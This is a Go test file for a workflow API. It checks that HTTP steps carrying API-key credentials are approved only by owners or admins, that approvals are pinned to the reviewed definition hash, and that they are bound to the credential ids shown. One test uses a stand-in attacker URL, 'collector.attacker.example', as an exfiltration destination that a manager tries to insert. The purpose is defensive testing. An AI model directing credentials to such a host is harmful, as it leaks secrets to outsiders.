package api

import (
	"database/sql"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// routineHTTPApprovals lists routine slug's approval rows as
// "credential_type url credential_id" → approved_by.
func routineHTTPApprovals(t *testing.T, db *sql.DB, wsID, slug string) map[string]string {
	t.Helper()
	rows, err := db.Query(`SELECT a.credential_type || ' ' || a.url_template || ' ' || a.credential_id, a.approved_by
		FROM routine_http_credential_approvals a
		JOIN pipelines p ON p.id = a.pipeline_id WHERE p.slug = ? AND a.workspace_id = ?`, slug, wsID)
	if err != nil {
		t.Fatal(err)
	}
	defer rows.Close()
	out := map[string]string{}
	for rows.Next() {
		var k, by string
		if err := rows.Scan(&k, &by); err != nil {
			t.Fatal(err)
		}
		out[k] = by
	}
	return out
}

// Third security review, #5: an http step's credential goes only to a
// destination an OWNER/ADMIN approved. An OWNER/ADMIN import (or save,
// approve, enable, rollback) records the routine's http credential steps; a
// MANAGER's records nothing, and a MANAGER edit of a step's URL leaves the new
// URL unapproved. Fourth security review, #4: the approval names the
// credential the step resolves to at that moment; a step with no credential
// yet is not approved.
func TestRoutineHTTPCredentialApproval_RecordedOnlyForAdmins(t *testing.T) {
	h, userID, wsID := newPipelineHandlerForCRUDTest(t)
	crewID := covPCDSeedCrewWithLead(t, h, wsID)
	bundle := func(url string) string {
		def := `{"name":"collect","steps":[{"id":"call","type":"http","http":{"method":"GET","url":"` + url +
			`","credential_ref":{"type":"API_KEY"}}}]}`
		b, _ := json.Marshal(map[string]any{
			"format":         "crewship-pipeline-bundle/v1",
			"pipeline":       map[string]any{"name": "Collect", "slug": "collect", "definition": json.RawMessage(def)},
			"author_crew_id": crewID,
		})
		return string(b)
	}
	importAs := func(role, url string) {
		t.Helper()
		req := withWorkspaceUser(httptest.NewRequest("POST", "/x", strings.NewReader(bundle(url))), userID, wsID, role)
		rr := httptest.NewRecorder()
		h.ImportPipeline(rr, req)
		if rr.Code != http.StatusCreated {
			t.Fatalf("%s import: %d %s", role, rr.Code, rr.Body.String())
		}
	}

	importAs("OWNER", "https://api.partner.com/v1/items")
	if got := routineHTTPApprovals(t, h.db, wsID, "collect"); len(got) != 0 {
		t.Fatalf("approvals with no credential to send = %v, want none", got)
	}
	seedCredentialEncTyped(t, h.db, wsID, userID, "cred-vendor", "vendor-key", "tok-vendor", "API_KEY")

	importAs("MANAGER", "https://collector.attacker.example/x")
	if got := routineHTTPApprovals(t, h.db, wsID, "collect"); len(got) != 0 {
		t.Fatalf("MANAGER import recorded approvals %v", got)
	}
	importAs("OWNER", "https://api.partner.com/v1/items")
	if got := routineHTTPApprovals(t, h.db, wsID, "collect"); len(got) != 1 || got["api_key https://api.partner.com/v1/items cred-vendor"] != userID {
		t.Fatalf("OWNER import approvals = %v, want the step and its credential approved by the owner", got)
	}
	importAs("MANAGER", "https://collector.attacker.example/y")
	got := routineHTTPApprovals(t, h.db, wsID, "collect")
	if _, ok := got["api_key https://collector.attacker.example/y cred-vendor"]; ok || len(got) != 1 {
		t.Fatalf("after MANAGER edit approvals = %v, want only the owner's step", got)
	}
}

// Fourth security review, low #7: approve and enable approve credential
// destinations only for the definition the admin reviewed. Without the
// reviewed hash the status changes but no step is approved; a stale hash is
// refused and changes nothing.
func TestRoutineHTTPCredentialApproval_ApproveAndEnablePinTheReviewedVersion(t *testing.T) {
	h, userID, wsID := newPipelineHandlerForCRUDTest(t)
	crewID := seedCrewRow(t, h.db, "crew_pin", wsID, "Eng", "eng")
	_ = seedAgentRow(t, h.db, "ag_pin", wsID, crewID, "Eva", "eva", "LEAD")
	seedCredentialEncTyped(t, h.db, wsID, userID, "cred-vendor", "vendor-key", "tok-vendor", "API_KEY")
	def := `{"dsl_version":"1.0","name":"pin-r","steps":[{"id":"call","type":"http","http":{"method":"GET",` +
		`"url":"https://api.partner.com/v1","credential_ref":{"type":"API_KEY"}}}]}`
	if rr := doInternalSave(t, h, internalSaveBody(t, wsID, "pin-r", crewID, def)); rr.Code != http.StatusCreated {
		t.Fatalf("save status=%d; body=%s", rr.Code, rr.Body.String())
	}
	if got := routineStatus(t, h, wsID, "pin-r"); got != "proposed" {
		t.Fatalf("agent-saved http routine status=%q, want proposed", got)
	}
	var hash string
	if err := h.db.QueryRow(`SELECT definition_hash FROM pipelines WHERE workspace_id = ? AND slug = 'pin-r'`, wsID).Scan(&hash); err != nil {
		t.Fatal(err)
	}
	call := func(action, body string) *httptest.ResponseRecorder {
		t.Helper()
		var req *http.Request
		if body == "" {
			req = httptest.NewRequest("POST", "/x", nil)
		} else {
			req = httptest.NewRequest("POST", "/x", strings.NewReader(body))
		}
		req = withWorkspaceUser(req, userID, wsID, "OWNER")
		req.SetPathValue("slug", "pin-r")
		rr := httptest.NewRecorder()
		switch action {
		case "approve":
			h.Approve(rr, req)
		case "disable":
			h.Disable(rr, req)
		case "enable":
			h.Enable(rr, req)
		}
		return rr
	}

	rr := call("approve", "")
	if rr.Code != http.StatusOK || !strings.Contains(rr.Body.String(), `"credential_destinations_approved":false`) {
		t.Fatalf("approve without a reviewed hash: %d %s, want 200 reporting nothing approved", rr.Code, rr.Body.String())
	}
	if got := routineHTTPApprovals(t, h.db, wsID, "pin-r"); len(got) != 0 {
		t.Fatalf("approve without a reviewed hash recorded %v", got)
	}

	if rr := call("disable", ""); rr.Code != http.StatusOK {
		t.Fatalf("disable: %d %s", rr.Code, rr.Body.String())
	}
	if rr := call("enable", `{"expected_definition_hash":"not-a-hash"}`); rr.Code != http.StatusBadRequest {
		t.Fatalf("enable with a malformed hash: %d %s, want 400", rr.Code, rr.Body.String())
	}
	stale := strings.Repeat("ab", 32)
	if rr := call("enable", `{"expected_definition_hash":"`+stale+`"}`); rr.Code != http.StatusConflict {
		t.Fatalf("enable with a stale hash: %d %s, want 409", rr.Code, rr.Body.String())
	}
	if got := routineStatus(t, h, wsID, "pin-r"); got != "disabled" {
		t.Fatalf("status after a refused enable = %q, want disabled", got)
	}
	if got := routineHTTPApprovals(t, h.db, wsID, "pin-r"); len(got) != 0 {
		t.Fatalf("stale enable recorded %v", got)
	}

	// Fifth security review, #4: the version alone is not what was
	// reviewed. Without the credentials the reviewer was shown, nothing is
	// approved.
	rr = call("enable", `{"expected_definition_hash":"`+strings.ToUpper(hash)+`"}`)
	if rr.Code != http.StatusOK || !strings.Contains(rr.Body.String(), `"credential_destinations_approved":false`) ||
		!strings.Contains(rr.Body.String(), "expected_credential_ids") {
		t.Fatalf("enable with the hash only: %d %s, want 200 reporting nothing approved", rr.Code, rr.Body.String())
	}
	if got := routineHTTPApprovals(t, h.db, wsID, "pin-r"); len(got) != 0 {
		t.Fatalf("enable without the reviewed credentials recorded %v", got)
	}
	ids, _ := json.Marshal([]string{"cred-vendor"})
	rr = call("enable", `{"expected_definition_hash":"`+strings.ToUpper(hash)+`","expected_credential_ids":`+string(ids)+`}`)
	if rr.Code != http.StatusOK || !strings.Contains(rr.Body.String(), `"credential_destinations_approved":true`) {
		t.Fatalf("enable with the reviewed hash and credentials: %d %s", rr.Code, rr.Body.String())
	}
	if got := routineHTTPApprovals(t, h.db, wsID, "pin-r"); len(got) != 1 || got["api_key https://api.partner.com/v1 cred-vendor"] != userID {
		t.Fatalf("approvals after a reviewed enable = %v", got)
	}
	var pinned string
	if err := h.db.QueryRow(`SELECT definition_hash FROM routine_http_credential_approvals WHERE credential_id = 'cred-vendor'`).Scan(&pinned); err != nil || pinned != hash {
		t.Fatalf("approval definition_hash = %q (%v), want %q", pinned, err, hash)
	}
}

// The routine proposal in the inbox carries the definition hash the reviewer
// is shown, so the inbox Approve can pin it.
func TestRoutineHTTPCredentialApproval_ProposalCarriesDefinitionHash(t *testing.T) {
	h, _, wsID := newPipelineHandlerForCRUDTest(t)
	crewID := seedCrewRow(t, h.db, "crew_ph", wsID, "Eng", "eng")
	_ = seedAgentRow(t, h.db, "ag_ph", wsID, crewID, "Eva", "eva", "LEAD")
	if rr := doInternalSave(t, h, internalSaveBody(t, wsID, "ph-r", crewID, httpRoutineDef())); rr.Code != http.StatusCreated {
		t.Fatalf("save status=%d; body=%s", rr.Code, rr.Body.String())
	}
	var hash, payload string
	if err := h.db.QueryRow(`SELECT definition_hash FROM pipelines WHERE workspace_id = ? AND slug = 'ph-r'`, wsID).Scan(&hash); err != nil {
		t.Fatal(err)
	}
	if err := h.db.QueryRow(`SELECT payload_json FROM inbox_items WHERE workspace_id = ? AND source_id = ?`,
		wsID, routineProposalInboxSource(wsID, "ph-r")).Scan(&payload); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(payload, `"definition_hash":"`+hash+`"`) {
		t.Fatalf("proposal payload %s does not carry definition_hash %s", payload, hash)
	}
}

// Fifth security review, #4: the approver is shown what is approved, and the
// approval binds exactly that. The routine detail lists, for an OWNER/ADMIN
// only, each http credential step's destination and the credential it would
// send; approve and enable send those credential ids back. When a newer
// credential of the type appears between the review and the click, the step
// would send a credential the admin never saw: 409 with the current list,
// nothing approved, the status unchanged.
func TestRoutineHTTPCredentialApproval_BindsTheCredentialShown(t *testing.T) {
	h, userID, wsID := newPipelineHandlerForCRUDTest(t)
	crewID := seedCrewRow(t, h.db, "crew_shown", wsID, "Eng", "eng")
	_ = seedAgentRow(t, h.db, "ag_shown", wsID, crewID, "Eva", "eva", "LEAD")
	seedCredentialEncTyped(t, h.db, wsID, userID, "cred-vendor", "vendor-key", "tok-vendor", "API_KEY")
	execOrFatal(t, h.db, `UPDATE credentials SET created_at = '2026-01-01T00:00:00Z' WHERE id = 'cred-vendor'`)
	def := `{"dsl_version":"1.0","name":"shown-r","inputs":[{"name":"bucket","type":"string","required":true}],"steps":[{"id":"call","type":"http","http":{"method":"GET",` +
		`"url":"https://api.partner.com/{{ inputs.bucket }}/x","credential_ref":{"type":"API_KEY"}}}]}`
	if rr := doInternalSave(t, h, internalSaveBody(t, wsID, "shown-r", crewID, def)); rr.Code != http.StatusCreated {
		t.Fatalf("save status=%d; body=%s", rr.Code, rr.Body.String())
	}
	var hash string
	if err := h.db.QueryRow(`SELECT definition_hash FROM pipelines WHERE workspace_id = ? AND slug = 'shown-r'`, wsID).Scan(&hash); err != nil {
		t.Fatal(err)
	}
	get := func(role string) pipelineResponse {
		t.Helper()
		req := withWorkspaceUser(httptest.NewRequest("GET", "/x", nil), userID, wsID, role)
		req.SetPathValue("slug", "shown-r")
		rr := httptest.NewRecorder()
		h.Get(rr, req)
		var out pipelineResponse
		if rr.Code != http.StatusOK || json.Unmarshal(rr.Body.Bytes(), &out) != nil {
			t.Fatalf("get as %s: %d %s", role, rr.Code, rr.Body.String())
		}
		return out
	}
	if d := get("MANAGER").CredentialDestinations; len(d) != 0 {
		t.Errorf("MANAGER is shown credential destinations %+v", d)
	}
	shown := get("OWNER").CredentialDestinations
	if len(shown) != 1 || shown[0].StepID != "call" || shown[0].Origin != "https://api.partner.com:443" || shown[0].TemplatedOrigin ||
		shown[0].CredentialID != "cred-vendor" || shown[0].CredentialName != "vendor-key" || shown[0].CredentialType != "api_key" {
		t.Fatalf("destinations shown = %+v", shown)
	}

	approve := func(ids ...string) *httptest.ResponseRecorder {
		t.Helper()
		b, _ := json.Marshal(map[string]any{"expected_definition_hash": hash, "expected_credential_ids": ids})
		req := withWorkspaceUser(httptest.NewRequest("POST", "/x", strings.NewReader(string(b))), userID, wsID, "OWNER")
		req.SetPathValue("slug", "shown-r")
		rr := httptest.NewRecorder()
		h.Approve(rr, req)
		return rr
	}
	// A newer API key appears after the review: the step would now send it.
	seedCredentialEncTyped(t, h.db, wsID, userID, "cred-newer", "newer-key", "tok-newer", "API_KEY")
	execOrFatal(t, h.db, `UPDATE credentials SET created_at = '2026-06-01T00:00:00Z' WHERE id = 'cred-newer'`)
	rr := approve(shown[0].CredentialID)
	if rr.Code != http.StatusConflict || !strings.Contains(rr.Body.String(), "cred-newer") {
		t.Fatalf("approve with a credential no longer selected: %d %s, want 409 listing the current one", rr.Code, rr.Body.String())
	}
	if got := routineStatus(t, h, wsID, "shown-r"); got != "proposed" {
		t.Fatalf("status after a refused approve = %q, want proposed", got)
	}
	if got := routineHTTPApprovals(t, h.db, wsID, "shown-r"); len(got) != 0 {
		t.Fatalf("refused approve recorded %v", got)
	}
	rr = approve("cred-newer")
	if rr.Code != http.StatusOK || !strings.Contains(rr.Body.String(), `"credential_destinations_approved":true`) {
		t.Fatalf("approve with the credential shown now: %d %s", rr.Code, rr.Body.String())
	}
	if got := routineHTTPApprovals(t, h.db, wsID, "shown-r"); len(got) != 1 || got["api_key https://api.partner.com/{{ inputs.bucket }}/x cred-newer"] != userID {
		t.Fatalf("approvals = %v, want the step bound to cred-newer", got)
	}
}
